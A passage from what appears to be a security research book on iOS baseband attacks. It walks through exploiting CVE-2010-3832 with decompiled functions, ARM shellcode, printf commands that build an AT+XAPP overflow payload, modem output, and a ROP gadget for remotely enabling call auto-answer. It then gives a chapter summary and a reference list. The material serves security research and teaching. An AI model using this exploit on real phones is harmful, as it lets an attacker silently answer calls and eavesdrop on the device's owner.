
as a so-called ATC profile. After you have identified a function manipulating this ATC profile using error strings, you can hunt down the functions reading to and writing from NVRAM and figure out the in-memory format of the ATC profile. You then see that the following function get_at_sreg_value is called to query register Sn with k set to zero.

```
/* 0x001B9F1B */
uint32_t __fastcall get_at_sreg_base_ptr(uint32_t a1, uint32_t a2)
{
    uint32_t * t1;
    uint32_t t2;
    uint32_t result;

    t1 = sWord_B01B204C[15 * a1];
    t2 = sWord_B01B23D0[17 * a2];
    if (t1[12] )
        result = t2[14] + t1[13];
    else
        result = 0;
    return result;
}
/* 0x001C5A87 */ uint32_t __fastcall get_at_sreg_value(uint32_t k, uint32_t n)
{
    return *(get_at_sreg_base_ptr(9, k) + n + 8);
}
```

The plan takes shape: Using the knowledge gained from the previous functions allows you to set the S0 register remotely using a very short program. As a first step, you can write a little assembly program to set the S0 ring counter using the at+xapp overflow. An example looks like this:

```
00000000 <write_atos_reg>:
   0:   2107       movs r1, #7        /* * can't load #9 directly (whitespace) */
   2:   1c88       adds r0, r1, #2    /* r0 = 9 */
   4:   1a49       subs r1, r1, r1    /* r1 = 0 */
   6:   47a8       blx r5             /* call 0x001B9F1B */
   8:   2401       movs r4, #1
   a:   7204       strb r4, [r0, #8]  /* set S0 = 1 */
   c:   1b20       subs r0, r4, r0    /* r0 = 0, indicates ERROR */
   e:   b00a       add sp, #0x28      /* adjust stack pointer */
  10:   bd70       pop {r4, r5, r6, pc} /* clean continuation */
  12:   46c0       nop                /* nop needed to align to word boundary */
```

A primitive way to test the above code then is the following:

```
# printf 'AT*XAPP='\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF\xFF' > xapp-bin
# printf '4444\x1b\x9f\x1b\x0b\x0666667777\xF5\x2C\x0B\x0B\x00' >> xapp-bin
# printf '\x70\x21\x88\x1b\xc4\x59\xa1\x7a\x48\x47\x01\x24\x04' >> xapp-bin
# printf '\x71\x20\x1b\x1b\x0b\x0a\x0b\x07\x0a\x0b\x0c\x0d\x0e\x0f\x10' >> xapp-bin
# ./modem -cat xapp-bin *
```

```
Sending command to modem: AT
---+-
AT
OK
Sending command to modem: AT+XAPP="****************************444466667
7777,
?!?I?GSr
p???
---+-
AT+XAPP="****************************444466667777,
?!?I?GSr
p?XF"
ERROR
# /sendmodem 'ATS0?'
Sending command to modem: AT
AT
OK
Sending command to modem: ATS0?
---+-
ATS0?
001
OK
#
```

As you see, the at+xapp payload manages to set the S0 register to one. If you call the iPhone now, it will automatically answer the call after the first ring. Let us now come to the last step and build the payload for switching on this feature remotely.

Modifying the above payload slightly to crash instead of writing the value, you can find out that the S0 register lives at address 0x800D2768 in memory. As an example, you could now use the following gadget to turn on auto-answer remotely:

```
0xa01EC43C 1C 61 C4 E5
0xa01EC440 F0 81 BD E8
STRB R6, [R4,#0x11C]
LDMFD SP!, {R4-R8,PC}
```

Note that you need to have continuation of execution after writing the value 1 to the above-mentioned address. Altogether this gives us a single message less than 100 bytes that succinctly demonstrating the exploitability of CVE-2010-3832.

## Summary

We have given a thorough introduction to baseband attacks against iOS devices. From instilling you with background knowledge on cellular networks, we moved to showing you the inner workings of real-time operating systems running on the baseband chips of the various generations of iOS devices and the intricacies of their heap memory managers.

These rather theoretical aspects were then counterbalanced with a quick-start guide for getting a quick and dirty OpenBTS setup up-and-running. This setup allows you to run your own GSM test network for researching over-the-air baseband attacks in the lab.

We then dissected the actual cellular stacks and discussed their attack surface. We showed you techniques to use to find bugs yourself. Finally, we provided examples of two public vulnerabilities (one local, one remote) and explained the workings of the ultrasn0w unlock.

## Resources

The following resources were indispensable in writing this book.

- www.mediapost.com/publications/article/116920/
- www.f-secure.com/weblog/archives/00001814.html
- www.jailbreakme.com
- www.jailbreakme.com/star
- http://dvlabs.tippingpoint.com/blog/2010/02/15/pwn2own-2010
- http://seriot.ch/resources/talks_papers/iPhonePrivacy.pdf
- http://theiphonewiki.com/wiki/index.php?title=LibTiff
- Enterprise iOS, www.enterpriseios.com
- Managing iOS Devices with OS X Lion Server by Arek Dreyer (Peachpit Press 2011)
- “Local and Push Notification Programming Guide,” iOS Dev Center, http://developer.apple.com/library/ios/#documentation/NetworkingInternet/Conceptual/RemoteNotificationsPG/
- “iOS Configuration Profile Reference,” iOS Dev Center, http://developer.apple.com/library/ios/#/featuredarticles/iPhoneConfigurationProfileRef/
- “Deploying iPhone and iPad Mobile Device Management,” http://images.apple.com/iphone/business/docs/iOS_MDM.pdf
- David Schuetz, “Inside Apple’s MDM Black Box,” BlackHat USA 2011 https://media.blackhat.com/bh-us-11/Schuetz/BH_US_11_Schuetz_InsideAppleMDM_slides.pdf
- David Schuetz, “The iOS MDM Protocol,” BlackHat USA 2011 https://media.blackhat.com/bh-us-11/Schuetz/BH_US_11_Schuetz_InsideAppleMDM_wp.pdf
- Jean-Baptiste Bédrune and Jean Sigwald, “iPhone data protection in depth,” Hack in the Box Security Conference, Amsterdam 2011 http://code.google.com/p/iphone-data-protection
- Jean-Baptiste Bédrune and Jean Sigwald, “iPhone data protection tools,” http://code.google.com/p/iphone-data-protection
- Andrey Belenko, “Overcoming iOS Data Protection to Re-Enable iPhone Forensics,” BlackHat USA 2011
- Dino Dai Zovi, “Apple iOS Security Evaluation: Vulnerability Analysis and Data Encryption,” BlackHat USA 2011 http://www.blackhat.com/presentations/bh-usa-11/Dai_Zovi/BH_US_11_Dai_Zovi_Apple_iOS_Security_WP.pdf
- “PBKDF2,” Wikipedia, http://en.wikipedia.org/wiki/PBKDF2
- www.freebsd.org/doc/en_US.ISO8859-1/books/arch-handbook/mac-synopsis.html
- www.blackhat.com/presentations/bh-dc-10/Seriot_Nicolas/BlackHat-DC-2010-Seriot-iPhone-Privacy-wp.pdf
- http://developer.apple.com/library/mac/#documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html
- http://reverse.put.as/2011/09/14/apple-sandbox-guide-v1-0/
- https://github.com/kennytm/Miscellaneous/blob/master/dyld_decache.cpp
- www.semanticscope.com/research/BHDC2011/BHDC2011-Paper.pdf
- Fuzzing: Brute Force Vulnerability Discovery, Sutton, Greene, and Amini
- Fuzzing for Software Security Testing and Quality Assurance, Takanen, DeMott, Miller
- www.ietf.org/rfc/rfc2616.txt
- www.blackhat.com/presentations/bh-usa-09/MILLER/BHUSA09-Miller-FuzzingPhone-PAPER.pdf
- "Heap Feng Shui in JavaScript," www.pphireedom.org/research/heap-feng-shui/
- "Attacking the WebKit Heap," www.immunityinc.com/infiltrate/2011/presentations/webkit_heap.pdf
- The Mac Hacker's Handbook, Chapter 8
- "Analysis of the jailbreakme v3 font exploit," http://esec-lab.sogeti.com/post/Analysis-of-the-jailbreakme-v3-font-exploit
- "Engineering Heap Overflow Exploits with JavaScript," www.usenix.org/event/woot08/tech/full_papers/daniel.pdf
- "Analysis of the jailbreakme v3 font exploit," http://esec-lab.sogeti.com/post/Analysis-of-the-jailbreakme-v3-font-exploit
- "Return-oriented Programming for the ARM Architecture," Tim Kornau http://static.googleusercontent.com/external_content/untrusted_dlcp/www.synamics.com/en/downloads/kornau-tim--diplomarbeit--rop.pdf
- "Getting around non-executable stack (and fix)," Solar Designer http://insecu.org/sploits/linux.libc.return.lpr.sploit.html
- "ROP and iPhone," http://blog.zynamics.com/2010/04/16/rop-and-iphone/
- "Practical return-oriented programming," Dino Dai Zovi http://traileofbits.files.wordpress.com/2010/04/practical-rop.pdf
- www.eetimes.com/design/embedded/4207336/Bill-Lamie--Story-of-a-man-and-his-real-time-operating-systems
- www.ertos.nicta.com.au/software/xenge/iguana-project/latest/iguana_talk.pdf
- www.ertos.nicta.com.au/software/xenge/iguana-project/latest/iguana_dev_talk.pdf
- www.ertos.nicta.com.au/software/xenge/iguana-project/latest/userman.pdf
- http://gnuradio.org/redmine/projects/gnuradio/wiki/OpenBTSClocks
- Edward C. Lamie: Real-time Embedded Multithreading: Using ThreadX and ARM, CMP, ISBN 1578201349, 356 pages, 2005.
- Halvar Flake: "More Fun With Graphics," Black Hat Federal 2003 www.blackhat.com/presentations/bh-federal-03/bh-fed-03-halvar.pdf
- Enrico Perla, Massimiliano Oldani: "A Guide to Kernel Exploitation: Attacking the Core," Syngress, ISBN: 1597494860, 442 pages, 2010.
